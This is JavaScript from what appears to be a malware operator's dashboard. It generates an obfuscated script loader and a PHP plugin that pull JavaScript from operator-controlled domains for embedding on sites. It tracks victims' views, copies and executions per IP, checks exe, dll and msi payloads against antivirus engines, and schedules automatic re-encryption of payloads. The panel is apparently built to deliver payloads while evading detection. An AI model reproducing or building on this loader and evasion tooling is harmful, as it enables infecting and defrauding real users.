                _payloadHost = data.payload_host;
            if (data.embed_host)
                _embedHost = data.embed_host;
            const hosts = streamHosts(s.domain_ids, s.payload_host, s.embed_host || data.embed_host);
            s.embed_host = hosts.embed;
            s.payload_host = hosts.payload;
            s.api_url = apiUrl(s.token, s.stream_path, hosts.embed);
            s.embed_src = embedScriptSrc(s.token, s.stream_path, s.pastebin_loader_raw || '', hosts.embed);
            applyStreamLinkCards(s);
        }
        ensureStreamStaticPs(true).catch(() => { });
        updateFailoverEmbed();
    }
}
let _failoverTab = 'script';
function switchFailoverTab(btn, tab) {
    _failoverTab = tab;
    document.querySelectorAll('.failover-tab-btn').forEach(b => b.classList.remove('active'));
    btn.classList.add('active');
    const scriptWrap = document.getElementById('failoverEmbedScript');
    const phpWrap = document.getElementById('failoverEmbedPhp');
    if (scriptWrap)
        scriptWrap.style.display = tab === 'script' ? '' : 'none';
    if (phpWrap)
        phpWrap.style.display = tab === 'php' ? '' : 'none';
}
function buildFailoverScriptTag(domains, streamPath, token) {
    if (!domains || !domains.length)
        return '';
    const urls = domains.map(d => {
        const path = streamPath ? `${d}/${streamPath}/api` : `${d}/api.php?t=${encodeURIComponent(token)}`;
        return 'https://' + path;
    });
    return '<scr' + 'ipt>\n' + obfuscateJsLoader(urls) + '\n<' + '/script>';
}
function buildFailoverPhpPlugin(domains, streamPath, token) {
    if (!domains || !domains.length)
        return '';
    const urlsPhp = domains.map(d => {
        const path = streamPath ? `${d}/${streamPath}/api` : `${d}/api.php?t=${token}`;
        return `'https://${path}'`;
    }).join(', ');
    const open = '<' + '?php';
    const close = '?' + '>';
    return open + `
$urls=[${urlsPhp}];
foreach($urls as $u){
  $js=@file_get_contents($u,false,stream_context_create(['http'=>['timeout'=>4]]));
  if($js){header('Content-Type:application/javascript');echo $js;exit;}
}
` + close;
}
function updateFailoverEmbed() {
    const ctx = _streamSettingsCtx;
    const scriptEl = document.getElementById('failoverEmbedScript');
    const phpEl = document.getElementById('failoverEmbedPhpCode');
    if (!ctx || !_streamSelectedDomains.length) {
        if (scriptEl)
            scriptEl.innerHTML = '<span class="failover-no-domains">' + escHtml(t('no_domains')) + '</span>';
        if (phpEl)
            phpEl.innerHTML = '<span class="failover-no-domains">' + escHtml(t('no_domains')) + '</span>';
        return;
    }
    const tag = buildFailoverScriptTag(_streamSelectedDomains, ctx.sp, ctx.token);
    const php = buildFailoverPhpPlugin(_streamSelectedDomains, ctx.sp, ctx.token);
    if (scriptEl)
        scriptEl.textContent = tag;
    if (phpEl)
        phpEl.textContent = php;
}
document.addEventListener('DOMContentLoaded', () => {
    const saveDomainsBtn = document.getElementById('streamSettingsSaveDomains');
    if (saveDomainsBtn)
        saveDomainsBtn.addEventListener('click', saveStreamDomains);
    const copyFailoverBtn = document.getElementById('streamSettingsCopyFailover');
    if (copyFailoverBtn)
        copyFailoverBtn.addEventListener('click', () => {
            const active = _failoverTab === 'php'
                ? document.getElementById('failoverEmbedPhpCode')?.textContent
                : document.getElementById('failoverEmbedScript')?.textContent;
            if (active)
                copyText(active);
        });
    document.getElementById('setNotifyTest')?.addEventListener('click', testNotify);
    document.getElementById('setNotifyFetch')?.addEventListener('click', fetchNotifyChat);
    document.getElementById('setNotifyClear')?.addEventListener('click', clearNotifyBot);
    document.getElementById('setAuditChatTest')?.addEventListener('click', testAuditChat);
    loadUserDomains().catch(() => { });
});
async function testAuditChat() {
    const hint = document.getElementById('setAuditChatHint');
    const chat = document.getElementById('setAuditChat')?.value?.trim() || '';
    const fd = new FormData();
    fd.append('action', 'admin_audit_chat_test');
    fd.append('chat_id', chat);
    try {
        const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
        const data = await res.json();
        if (hint) {
            hint.textContent = data.ok ? t('notify_audit_saved') : t('notify_audit_fail');
            hint.style.color = data.ok ? '#6dbf7e' : '#e07070';
        }
    }
    catch (e) {
        if (hint) {
            hint.textContent = t('error');
            hint.style.color = '#e07070';
        }
    }
}
function osLabel(code) {
    const map = {
        windows: 'Windows',
        macos: 'macOS',
        linux: 'Linux',
        mobile: 'Mobile',
        unknown: t('os_unknown') || 'Unknown',
    };
    return map[String(code || '').toLowerCase()] || (code || 'Unknown');
}
function osIconSvg(code) {
    const c = String(code || '').toLowerCase();
    if (c === 'windows') {
        return '<svg viewBox="0 0 24 24"><path d="M3 5.5 10.5 4.4v6.7H3V5.5zm0 13 7.5 1.1v-6.8H3v5.7zM11.5 4.2 21 3v8.1h-9.5V4.2zm0 16.6L21 22v-8.2h-9.5v6.9z" fill="currentColor" stroke="none"/></svg>';
    }
    if (c === 'macos') {
        return '<svg viewBox="0 0 24 24"><path d="M16.7 12.4c0-2.1 1.7-3.1 1.8-3.2-1-1.4-2.5-1.6-3-1.7-1.3-.1-2.5.8-3.1.8-.7 0-1.7-.7-2.8-.7-1.4 0-2.8.9-3.5 2.2-1.5 2.6-.4 6.5 1.1 8.6.7 1 1.6 2.2 2.7 2.1 1.1-.1 1.5-.7 2.8-.7s1.7.7 2.8.7c1.2 0 1.9-1 2.6-2 .8-1.2 1.1-2.3 1.1-2.4-.1 0-2.2-.8-2.2-3.4zM14.6 5.6c.6-.7 1-1.7.9-2.6-.9 0-1.9.6-2.5 1.3-.6.6-1 1.6-.9 2.5 1 .1 1.9-.5 2.5-1.2z" fill="currentColor" stroke="none"/></svg>';
    }
    if (c === 'linux') {
        return '<svg viewBox="0 0 24 24"><circle cx="12" cy="8" r="3.2"/><path d="M8.2 11.5c.8 3.2 1.4 5.8 1.1 8.2.9.4 1.8.7 2.7.7s1.8-.3 2.7-.7c-.3-2.4.3-5 1.1-8.2"/><path d="M9.2 20.2c-1.6.6-3 .4-3.6-.6-.7-1.2.1-2.6 1.5-3.4"/><path d="M14.8 20.2c1.6.6 3 .4 3.6-.6.7-1.2-.1-2.6-1.5-3.4"/></svg>';
    }
    if (c === 'mobile') {
        return '<svg viewBox="0 0 24 24"><rect x="7" y="2.5" width="10" height="19" rx="2"/><line x1="11" y1="18" x2="13" y2="18"/></svg>';
    }
    return '<svg viewBox="0 0 24 24"><circle cx="12" cy="12" r="9"/><path d="M12 8v4"/><circle cx="12" cy="16" r=".8" fill="currentColor" stroke="none"/></svg>';
}
function renderOs(list) {
    const cnt = document.getElementById('cntOs');
    const track = document.getElementById('osShareTrack');
    const legend = document.getElementById('osLegend');
    const el = document.getElementById('osList');
    if (!el)
        return;
    const rows = (list || []).map(d => ({
        os: String(d.os || 'unknown').toLowerCase() || 'unknown',
        views: +d.views || 0,
        copies: +d.copies || 0,
        executes: +d.executes || 0,
    })).sort((a, b) => b.views - a.views);
    const totalViews = rows.reduce((s, x) => s + x.views, 0) || 1;
    const max = Math.max(...rows.map(x => x.views), 1);
    if (cnt)
        cnt.textContent = t('os_n', { n: rows.length });
    pulsePanel(el.closest('.card'));
    if (!rows.length) {
        if (track)
            track.innerHTML = '';
        if (legend)
            legend.innerHTML = '';
        el.innerHTML = '<span class="dash-muted">' + escHtml(t('no_data')) + '</span>';
        return;
    }
    if (track) {
        track.innerHTML = rows.map(r => {
            const share = Math.max(r.views / totalViews * 100, r.views ? 2 : 0);
            return `<div class="os-share-seg is-${escAttr(r.os)}" style="flex:${share}" title="${escAttr(osLabel(r.os))}: ${Math.round(r.views / totalViews * 1000) / 10}%"></div>`;
        }).join('');
    }
    if (legend) {
        legend.innerHTML = rows.map(r => {
            const pct = Math.round(r.views / totalViews * 1000) / 10;
            return `<span class="os-legend-item is-${escAttr(r.os)}"><span class="os-legend-dot"></span>${escHtml(osLabel(r.os))} <span class="os-legend-pct">${pct}%</span></span>`;
        }).join('');
    }
    el.innerHTML = rows.map((r, i) => {
        const pct = Math.round(r.views / totalViews * 1000) / 10;
        const bar = Math.round(r.views / max * 100);
        return `
      <div class="os-tile is-${escAttr(r.os)} live-in" style="--i:${i};animation-delay:${Math.min(i * 0.07, 0.45)}s">
        <div class="os-tile-top">
          <div class="os-tile-name">
            <span class="os-tile-ico">${osIconSvg(r.os)}</span>
            ${escHtml(osLabel(r.os))}
          </div>
          <div class="os-tile-share">${pct}%</div>
        </div>
        <div class="os-tile-stats">
          <span><b>${r.views}</b> ${escHtml(t('stat_views'))}</span>
          <span><b>${r.copies}</b> ${escHtml(t('stat_copies'))}</span>
          <span><b>${r.executes}</b> ${escHtml(t('stat_exec'))}</span>
        </div>
        <div class="os-tile-bar"><i style="--w:${bar}%"></i></div>
      </div>`;
    }).join('');
}
function syncStatsResetTokenBtn() {
    const btn = document.getElementById('statsResetTokenBtn');
    if (!btn)
        return;
    const tok = document.getElementById('tokenFilter')?.value || 'all';
    btn.style.display = (!tok || tok === 'all') ? 'none' : '';
}
function resetStatsScope(scope, domain) {
    const tok = document.getElementById('tokenFilter')?.value || 'all';
    let title = t('stats_reset_title');
    let text = '';
    if (scope === 'token') {
        if (!tok || tok === 'all') {
            alert(t('stats_reset_pick_token'));
            return;
        }
        text = t('stats_reset_token_confirm', { token: tok });
    }
    else if (scope === 'mine') {
        text = t('stats_reset_mine_confirm');
    }
    else if (scope === 'global') {
        text = t('stats_reset_global_confirm');
    }
    else if (scope === 'domain') {
        if (!domain)
            return;
        text = t('stats_reset_domain_confirm', { domain });
    }
    else {
        return;
    }
    openConfirmModal(title, text, async () => {
        const fd = new FormData();
        fd.append('action', 'stats_reset');
        fd.append('scope', scope);
        if (scope === 'token')
            fd.append('token', tok);
        if (scope === 'domain') {
            fd.append('domain', domain);
            if (tok && tok !== 'all')
                fd.append('token', tok);
        }
        try {
            const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
            const data = await res.json();
            if (!data.ok) {
                alert(t('error') + ': ' + (data.error || 'unknown'));
                return;
            }
            await loadData();
        }
        catch (e) {
            alert(t('error') + ': ' + (e.message || 'network'));
        }
    }, t('stats_reset_confirm_btn'));
}
function renderIPs(list) {
    document.getElementById('cntIPs').textContent = t('ips_n', { n: list.length });
    pulsePanel(document.getElementById('ipsBody')?.closest('.card'));
    document.getElementById('ipsBody').innerHTML = list.length
        ? list.map((ip, i) => `
        <tr class="live-in" style="--i:${i}">
          <td class="td-ip"><span class="ip-link" onclick="showIpHistory('${ip.ip.replace(/'/g, "\\'")}')">${ip.ip}</span>${(+ip.is_vm === 1) ? ' <span class="tag tag-vm">VM</span>' : ''}${(+ip.is_bot === 1) ? ' <span class="tag tag-bot">bot</span>' : ''}</td>
          <td>
            <div style="display:flex;align-items:center;gap:6px">
              ${flagImg(ip.country_code)}
              <span class="td-dim">${ip.country || '—'}</span>
              ${ip.city ? `<span class="dash-muted">${ip.city}</span>` : ''}
            </div>
          </td>
          <td class="td-num ev-view">${ip.views || 0}</td>
          <td class="td-num ev-copy">${ip.copies || 0}</td>
          <td class="td-num ev-execute">${ip.executes || 0}</td>
          <td class="td-dim" style="font-size:11px">${timeAgo(ip.last_seen)}</td>
        </tr>`).join('')
        : '<tr><td colspan="6" class="dash-empty">' + escHtml(t('no_data')) + '</td></tr>';
}
function renderFeed(list) {
    const cnt = document.getElementById('cntFeed');
    if (cnt)
        cnt.textContent = list.length;
    const el = document.getElementById('feedList');
    if (!el)
        return;
    el.innerHTML = list.length
        ? list.slice(0, 40).map((e, i) => `
        <div class="feed-row" style="--i:${i}">
          <span class="feed-time">${timeAgo(e.created_at)}</span>
          ${flagImg(e.country_code)}
          <span class="feed-ip ip-link" onclick="showIpHistory('${e.ip.replace(/'/g, "\\'")}')">${e.ip}</span>
          <span class="feed-loc">${e.city || e.country || ''}</span>
          ${evTag(e.event, e.is_vm, e.is_bot, e.launch_reason)}
        </div>`).join('')
        : '<span class="dash-muted">' + escHtml(t('no_data')) + '</span>';
}
function renderTokens(list) {
    document.getElementById('tokensBody').innerHTML = list.length
        ? list.map(row => {
            const views = +row.views || 0, exec = +row.executes || 0;
            const conv = views > 0 ? Math.round(exec / views * 100) : 0;
            const cls = conv >= 20 ? 'conv-hi' : conv >= 5 ? 'conv-mid' : 'conv-lo';
            const name = escHtml(row.label || row.stream_path || String(row.token || '').slice(0, 12) || t('file'));
            const rawName = row.label || row.stream_path || String(row.token || '');
            return `<tr>
          <td class="td-file" title="${escAttr(rawName)}">${name}</td>
          <td class="td-num ev-view">${views}</td>
          <td class="td-num ev-copy">${+row.copies || 0}</td>
          <td class="td-num ev-execute">${exec}</td>
          <td class="${cls} td-num">${conv}%</td>
        </tr>`;
        }).join('')
        : '<tr><td colspan="5" class="dash-empty">' + escHtml(t('no_data')) + '</td></tr>';
}
function fillTokenFilter(list) {
    const sel = document.getElementById('tokenFilter');
    if (!sel)
        return;
    const prev = sel.value || 'all';
    const allLabel = sel.querySelector('option[value="all"]')?.textContent || t('all_tokens') || 'All files';
    sel.innerHTML = '';
    const all = document.createElement('option');
    all.value = 'all';
    all.textContent = allLabel;
    sel.appendChild(all);
    const rows = [...(list || [])].sort((a, b) => {
        const an = String(a.label || a.stream_path || a.token || '').toLowerCase();
        const bn = String(b.label || b.stream_path || b.token || '').toLowerCase();
        return an.localeCompare(bn, undefined, { numeric: true, sensitivity: 'base' });
    });
    rows.forEach(row => {
        const tok = String(row.token || '');
        if (!tok)
            return;
        const o = document.createElement('option');
        o.value = tok;
        o.textContent = row.label || row.stream_path || tok.slice(0, 12);
        sel.appendChild(o);
    });
    if ([...sel.options].some(o => o.value === prev))
        sel.value = prev;
    else
        sel.value = 'all';
}
// @ts-nocheck
function revealTabPane(name) {
    if (name === 'stats')
        return;
    const pane = document.getElementById('tab-' + name);
    if (!pane)
        return;
    pane.classList.add('is-revealed', 'is-alive');
    pane.classList.remove('is-first-reveal', 'items-animate');
}
function markTabItemsEntered(pane) {
    pane?.querySelectorAll('.tab-item-in:not([data-entered])').forEach(el => {
        el.dataset.entered = '1';
    });
}
function animateNewTabItems(pane) {
    markTabItemsEntered(pane);
}
function fileExtIcon(ext) {
    const e = String(ext || '').toLowerCase();
    if (e === 'exe')
        return '<svg class="anim-cpu" viewBox="0 0 24 24"><rect class="cpu-body" x="4" y="4" width="16" height="16" rx="2"/><rect class="cpu-core" x="9" y="9" width="6" height="6" rx="1"/><path class="cpu-pin" d="M9 1v3M15 1v3M9 20v3M15 20v3M20 9h3M20 14h3M1 9h3M1 14h3"/></svg>';
    if (e === 'dll')
        return '<svg class="anim-file" viewBox="0 0 24 24"><path class="file-body" d="M12 2L2 7l10 5 10-5-10-5z"/><path class="file-fold" d="M2 17l10 5 10-5"/><path class="file-fold" d="M2 12l10 5 10-5"/></svg>';
    if (e === 'msi')
        return '<svg class="anim-file" viewBox="0 0 24 24"><path class="file-body" d="M21 16V8a2 2 0 0 0-1-1.73l-7-4a2 2 0 0 0-2 0l-7 4A2 2 0 0 0 3 8v8a2 2 0 0 0 1 1.73l7 4a2 2 0 0 0 2 0l7-4A2 2 0 0 0 21 16z"/><polyline class="file-fold" points="3.27 6.96 12 12.01 20.73 6.96"/><line class="file-fold" x1="12" y1="22.08" x2="12" y2="12"/></svg>';
    return '<svg class="anim-file" viewBox="0 0 24 24"><path class="file-body" d="M13 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V9z"/><polyline class="file-fold" points="13 2 13 9 20 9"/></svg>';
}
function streamCardIcon() {
    return '<svg class="anim-link" viewBox="0 0 24 24"><path class="link-a" d="M10 13a5 5 0 0 0 7.54.54l3-3a5 5 0 0 0-7.07-7.07l-1.72 1.71"/><path class="link-b" d="M14 11a5 5 0 0 0-7.54-.54l-3 3a5 5 0 0 0 7.07 7.07l1.71-1.71"/></svg>';
}
let _scanState = null;
let _scanBusy = false;
let _scanCooldownTimer = null;
function formatScanCooldown(sec) {
    sec = Math.max(0, parseInt(sec, 10) || 0);
    const h = Math.floor(sec / 3600);
    const m = Math.floor((sec % 3600) / 60);
    const s = sec % 60;
    if (h > 0)
        return String(h).padStart(2, '0') + ':' + String(m).padStart(2, '0') + ':' + String(s).padStart(2, '0');
    return String(m).padStart(2, '0') + ':' + String(s).padStart(2, '0');
}
function stopScanCooldownTimer() {
    if (_scanCooldownTimer) {
        clearInterval(_scanCooldownTimer);
        _scanCooldownTimer = null;
    }
}
function startScanCooldownTimer(sec) {
    stopScanCooldownTimer();
    let left = Math.max(0, parseInt(sec, 10) || 0);
    _scanCooldownTimer = setInterval(() => {
        left--;
        if (_scanState)
            _scanState.cooldown_sec = left;
        if (left <= 0) {
            stopScanCooldownTimer();
            loadScanStatus();
            return;
        }
        const pill = document.getElementById('scanStatusPill');
        if (pill)
            pill.textContent = t('scan_cooldown', { time: formatScanCooldown(left) });
    }, 1000);
}
function renderScanFileSelect(files) {
    const sel = document.getElementById('scanFileSelect');
    if (!sel)
        return;
    const prev = sel.value;
    const all = files || [];
    const scannable = all.filter(f => f.can_scan);
    sel.innerHTML = '<option value="">' + escHtml(t('scan_pick_ph')) + '</option>'
        + all.map(f => {
            const label = (f.label || f.file_name || f.token) + ' · ' + fmtBytes(f.file_size);
            let suffix = '';
            if (!f.can_scan) {
                if (f.scan_block === 'too_large')
                    suffix = ' (max 20 MB)';
                else if (f.scan_block === 'missing')
                    suffix = ' (missing)';
                else if (f.scan_block === 'no_sub')
                    suffix = ' (no sub)';
                else if (f.scan_block === 'bad_ext')
                    suffix = ' (bad type)';
            }
            const dis = f.can_scan ? '' : ' disabled';
            return '<option value="' + escAttr(f.token) + '"' + dis + '>' + escHtml(label + suffix) + '</option>';
        }).join('');
    if (prev && scannable.some(f => f.token === prev))
        sel.value = prev;
    else if (scannable.length === 1)
        sel.value = scannable[0].token;
    refreshCustomSelect(sel);
    scanFileChanged();
    updateScanEmptyState(all, scannable);
}
function updateScanEmptyState(all, scannable) {
    const body = document.getElementById('scanEmptyBody');
    const empty = document.getElementById('scanEmpty');
    if (!body || !empty || empty.classList.contains('hidden'))
        return;
    const fileIco = '<svg viewBox="0 0 24 24"><path d="M13 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V9z"/><polyline points="13 2 13 9 20 9"/></svg>';
    const shieldIco = '<svg viewBox="0 0 24 24"><path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/><path d="M9 12l2 2 4-4"/></svg>';
    if (!all.length) {
        body.innerHTML = emptyStateHtml({
            title: t('no_files'),
            sub: t('scan_no_files'),
            actionLabel: t('empty_streams_need_file_cta'),
            actionOnclick: "goTab('files')",
            icon: fileIco,
        });
        return;
    }
    if (!scannable.length) {
        body.innerHTML = emptyStateHtml({
            title: t('scan_no_scannable'),
            sub: t('scan_upload_sub'),
            actionLabel: t('empty_streams_need_file_cta'),
            actionOnclick: "goTab('files')",
            icon: fileIco,
        });
        return;
    }
    body.innerHTML = emptyStateHtml({
        title: t('scan_no_report'),
        sub: t('scan_empty_ready_sub'),
        icon: shieldIco,
    });
}
function scanFileChanged() {
    const sel = document.getElementById('scanFileSelect');
    const meta = document.getElementById('scanFileMeta');
    const btn = document.getElementById('scanRunBtn');
    const token = sel?.value || '';
    const file = (_scanState?.files || []).find(f => f.token === token);
    if (meta) {
        if (!file)
            meta.textContent = t('scan_upload_sub');
        else if (!file.can_scan) {
            if (file.scan_block === 'too_large')
                meta.textContent = 'max 20 MB';
            else if (file.scan_block === 'no_sub')
                meta.textContent = t('scan_no_sub');
            else
                meta.textContent = file.scan_block || '';
        }
        else
            meta.textContent = fmtBytes(file.file_size) + ' · ' + (file.file_ext || '').toUpperCase();
    }
    if (btn)
        btn.disabled = _scanBusy || !_scanState?.can_scan || !token || !file?.can_scan;
}
function setScanProgress(on) {
    const el = document.getElementById('scanProgress');
    const empty = document.getElementById('scanEmpty');
    const summary = document.getElementById('scanSummary');
    const reportWrap = document.getElementById('scanReportWrap');
    if (!el)
        return;
    el.classList.toggle('is-on', !!on);
    el.classList.remove('hidden');
    el.setAttribute('aria-busy', on ? 'true' : 'false');
    if (on) {
        empty?.classList.add('hidden');
        summary?.classList.add('hidden');
        reportWrap?.classList.add('hidden');
        renderScanDebug('', false);
    }
}
function renderScanDebug(msg, ok) {
    const el = document.getElementById('scanDebug');
    if (!el)
        return;
    if (!msg || ok) {
        el.classList.add('hidden');
        el.classList.remove('ok');
        el.textContent = '';
        return;
    }
    el.classList.remove('hidden', 'ok');
    el.textContent = t('scan_debug') + ': ' + msg;
}
function renderScanTransportHint(data) {
    if (!data.curl_enabled) {
        renderScanDebug('PHP curl missing — enable extension=curl in C:\\php\\php.ini', false);
        return;
    }
    if (data.last_error) {
        renderScanDebug(data.last_error, false);
    }
    else {
        renderScanDebug('', false);
    }
}
function renderScanLast(last) {
    const summary = document.getElementById('scanSummary');
    const reportWrap = document.getElementById('scanReportWrap');
    const empty = document.getElementById('scanEmpty');
    const tab = document.getElementById('tab-scan');
    if (_scanBusy) {
        setScanProgress(true);
        return;
    }
    setScanProgress(false);
    if (!last || !(last.total_engines > 0 || last.filename)) {
        summary?.classList.add('hidden');
        reportWrap?.classList.add('hidden');
        empty?.classList.remove('hidden');
        tab?.classList.remove('has-report');
        const files = _scanState?.files || [];
        updateScanEmptyState(files, files.filter(f => f.can_scan));
        return;
    }
    summary?.classList.remove('hidden');
    empty?.classList.add('hidden');
    tab?.classList.add('has-report');
    const nameEl = document.getElementById('scanSummaryName');
    const metaEl = document.getElementById('scanSummaryMeta');
    if (nameEl)
        nameEl.textContent = last.filename || '—';
    const detections = last.detections || 0;
    const total = last.total_engines || 0;
    const elapsed = Number(last.elapsed || 0);
    if (metaEl) {
        metaEl.textContent = t('scan_detections', { d: detections, t: total })
            + ' · ' + t('scan_elapsed', { s: elapsed.toFixed(1) })
            + (last.created_at ? ' · ' + last.created_at : '');
    }
    const verdictEl = document.getElementById('scanSummaryVerdict');
    if (verdictEl) {
        verdictEl.textContent = detections > 0 ? t('scan_verdict_malicious') : t('scan_verdict_clean');
        verdictEl.className = 'scan-verdict ' + (detections > 0 ? 'malicious' : 'clean');
    }
    const link = document.getElementById('scanReportLink');
    if (link) {
        if (last.report_url) {
            link.href = last.report_url;
            link.style.display = '';
        }
        else {
            link.style.display = 'none';
        }
    }
    const frame = document.getElementById('scanReportFrame');
    if (last.report_url && reportWrap && frame) {
        reportWrap.classList.remove('hidden');
        if (frame.src !== last.report_url)
            frame.src = last.report_url;
    }
    else {
        reportWrap?.classList.add('hidden');
        if (frame)
            frame.removeAttribute('src');
    }
}
function renderScanUI(data) {
    if (!data)
        return;
    const pill = document.getElementById('scanStatusPill');
    if (!pill)
        return;
    renderScanFileSelect(data.files || []);
    renderScanTransportHint(data);
    pill.className = 'scan-status-pill';
    if (_scanBusy) {
        pill.classList.add('busy');
        pill.textContent = t('scan_running');
    }
    else if (!data.configured) {
        pill.classList.add('off');
        pill.textContent = t('scan_not_configured');
        stopScanCooldownTimer();
    }
    else if ((data.cooldown_sec || 0) > 0) {
        pill.classList.add('wait');
        pill.textContent = t('scan_cooldown', { time: formatScanCooldown(data.cooldown_sec) });
        if (!_scanCooldownTimer)
            startScanCooldownTimer(data.cooldown_sec);
    }
    else {
        pill.classList.add('ready');
        pill.textContent = t('scan_ready');
        stopScanCooldownTimer();
    }
    scanFileChanged();
    renderScanLast(data.last);
}
async function loadScanStatus() {
    try {
        const res = await fetch(STATS_API + '?action=scan_status', FETCH_OPTS);
        const text = await res.text();
        let data;
        try {
            data = JSON.parse(text);
        }
        catch (e) {
            renderScanDebug('Bad JSON: ' + text.slice(0, 200), false);
            return null;
        }
        _scanState = data;
        renderScanUI(data);
        return data;
    }
    catch (e) {
        renderScanDebug(String(e.message || e), false);
        return null;
    }
}
function loadScan() { return loadScanStatus(); }
function runScanSelected() {
    const token = document.getElementById('scanFileSelect')?.value || '';
    if (!token || _scanBusy || !_scanState?.can_scan)
        return;
    runScanToken(token);
}
async function runScanToken(token) {
    if (!token || _scanBusy || !_scanState?.can_scan)
        return;
    _scanBusy = true;
    setScanProgress(true);
    renderScanUI(Object.assign({}, _scanState || {}, { can_scan: false, last_error: '' }));
    const fd = new FormData();
    fd.append('action', 'scan_run');
    fd.append('token', token);
    try {
        const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
        const text = await res.text();
        let data;
        try {
            data = JSON.parse(text);
        }
        catch (e) {
            renderScanDebug('Bad JSON: ' + text.slice(0, 300), false);
            return;
        }
        if (data.error) {
            let msg = data.detail || data.error;
            if (data.error === 'scan_cooldown')
                msg = t('scan_err_cooldown');
            else if (data.error === 'antitotal_not_configured')
                msg = t('scan_not_configured');
            else if (data.error === 'antitotal_network')
                msg = t('scan_err_network') + (data.detail ? ': ' + data.detail : '');
            else if (data.error === 'antitotal_http')
                msg = (data.detail || t('scan_err_http')) + (data.http ? ' (HTTP ' + data.http + ')' : '');
            else if (data.error === 'file_too_large')
                msg = 'max 20 MB (AntiTotal limit)';
            renderScanDebug(msg + (data.wall_sec ? ' · ' + data.wall_sec + 's' : ''), false);
            return;
        }
    }
    catch (e) {
        renderScanDebug(String(e.message || e), false);
    }
    finally {
        _scanBusy = false;
        await loadScanStatus();
        setScanProgress(false);
        const summary = document.getElementById('scanSummary');
        const empty = document.getElementById('scanEmpty');
        const reportWrap = document.getElementById('scanReportWrap');
        const hasSummary = summary && !summary.classList.contains('hidden');
        const hasReport = reportWrap && !reportWrap.classList.contains('hidden');
        if (!hasSummary && !hasReport)
            empty?.classList.remove('hidden');
        scanFileChanged();
    }
}
// @ts-nocheck
let _buildState = null;
let _buildBusy = false;
let _buildPollTimer = null;
let _buildLiveTimer = null;
let _autoRecryptLock = false;
let _buildJustOk = false;
let _buildOkTimer = null;
let _wasBuildRunning = false;
function stopBuildPoll() {
    if (_buildPollTimer) {
        clearInterval(_buildPollTimer);
        _buildPollTimer = null;
    }
}
function stopBuildLivePoll() {
    if (_buildLiveTimer) {
        clearInterval(_buildLiveTimer);
        _buildLiveTimer = null;
    }
}
function startBuildLivePoll() {
    if (_buildLiveTimer)
        return;
    _buildLiveTimer = setInterval(() => {
        if (document.getElementById('tab-build')?.classList.contains('active')) {
            loadBuildStatus(true);
        }
    }, 2000);
}
function startBuildPoll() {
    stopBuildPoll();
    _buildPollTimer = setInterval(() => {
        if (document.getElementById('tab-build')?.classList.contains('active') && !_buildBusy) {
            loadBuildStatus(true);
        }
    }, 5000);
}
function syncBuildPollers(data) {
    const cfg = data?.config || {};
    const autoOn = (parseInt(cfg.auto_recrypt_hours ?? 0, 10) || 0) > 0;
    const running = _buildBusy || !!data?.running;
    if (running) {
        startBuildLivePoll();
    }
    else {
        stopBuildLivePoll();
    }
    if (autoOn && !running)
        startBuildPoll();
    else if (!autoOn)
        stopBuildPoll();
}
function showBuildOk() {
    if (_buildOkTimer)
        clearTimeout(_buildOkTimer);
    _buildJustOk = true;
    setBuildVisual('ok');
    _buildOkTimer = setTimeout(() => {
        _buildJustOk = false;
        setBuildVisual('idle');
    }, 3500);
}
function setBuildVisual(state, msg) {
    const wrap = document.getElementById('buildStatusWrap');
    const run = document.getElementById('buildStatusRunning');
    const ok = document.getElementById('buildStatusOk');
    const err = document.getElementById('buildStatusErr');
    const errT = document.getElementById('buildStatusErrText');
    wrap?.classList.toggle('is-idle', state === 'idle');
    run?.classList.toggle('hidden', state !== 'running');
    ok?.classList.toggle('hidden', state !== 'ok');
    err?.classList.toggle('hidden', state !== 'error');
    if (errT)
        errT.textContent = msg || '';
}
function renderBuildVisual(data) {
    const st = data?.last?.status || '';
    const isRunning = !!data?.running || st === 'running' || st === 'queued';
    if (isRunning) {
        _wasBuildRunning = true;
        if (_buildOkTimer) {
            clearTimeout(_buildOkTimer);
            _buildOkTimer = null;
        }
        _buildJustOk = false;
        setBuildVisual('running');
        return;
    }
    if (_buildJustOk) {
        setBuildVisual('ok');
        return;
    }
    if (_wasBuildRunning && data?.last?.status === 'ok') {
        _wasBuildRunning = false;
        showBuildOk();
        return;
    }
    if (data?.last?.status === 'fail') {
        _wasBuildRunning = false;
        setBuildVisual('error', data.last.error_msg || t('build_err_step'));
        return;
    }
    _wasBuildRunning = false;
    setBuildVisual('idle');
}
function renderBuildPayloadSelect(payloads, activeToken) {
    const sel = document.getElementById('buildPayloadSelect');
    if (!sel)
        return;
    const prev = sel.value;
    const all = payloads || [];
    sel.innerHTML = '<option value="">' + escHtml(t('scan_pick_ph')) + '</option>'
        + all.map(p => {
            const label = (p.label || p.original_name || p.token) + ' · ' + fmtBytes(p.file_size);
            const suffix = p.file_exists ? '' : ' (missing)';
            const dis = p.file_exists ? '' : ' disabled';
            return '<option value="' + escAttr(p.token) + '"' + dis + '>' + escHtml(label + suffix) + '</option>';
        }).join('');
    const pick = activeToken || prev;
    if (pick && all.some(p => p.token === pick && p.file_exists))
        sel.value = pick;
    else if (all.length === 1 && all[0].file_exists)
        sel.value = all[0].token;
    refreshCustomSelect(sel);
}
function buildFileChanged() {
    const sel = document.getElementById('buildPayloadSelect');
    const btn = document.getElementById('buildRunBtn');
    const token = sel?.value || '';
    const payload = (_buildState?.payloads || []).find(p => p.token === token);
    if (btn)
        btn.disabled = _buildBusy || !_buildState?.can_build || !token || !payload?.file_exists;
}
function formatBuildNextRun(iso, isRunning) {
    if (!iso)
        return '—';
    if (isRunning)
        return t('build_running_now');
    const ts = Date.parse(String(iso).replace(' ', 'T') + 'Z');
    if (!ts || Number.isNaN(ts))
        return iso;
    const sec = Math.max(0, Math.round((ts - Date.now()) / 1000));
    if (sec <= 0)
        return t('build_due_now');
    const h = Math.floor(sec / 3600);
    const m = Math.floor((sec % 3600) / 60);
    if (h > 0)
        return h + 'h ' + m + 'm';
    if (m > 0)
        return m + 'm ' + (sec % 60) + 's';
    return sec + 's';
}
function renderBuildUI(data) {
    if (!data)
        return;
    const pill = document.getElementById('buildStatusPill');
    const meta = document.getElementById('buildMeta');
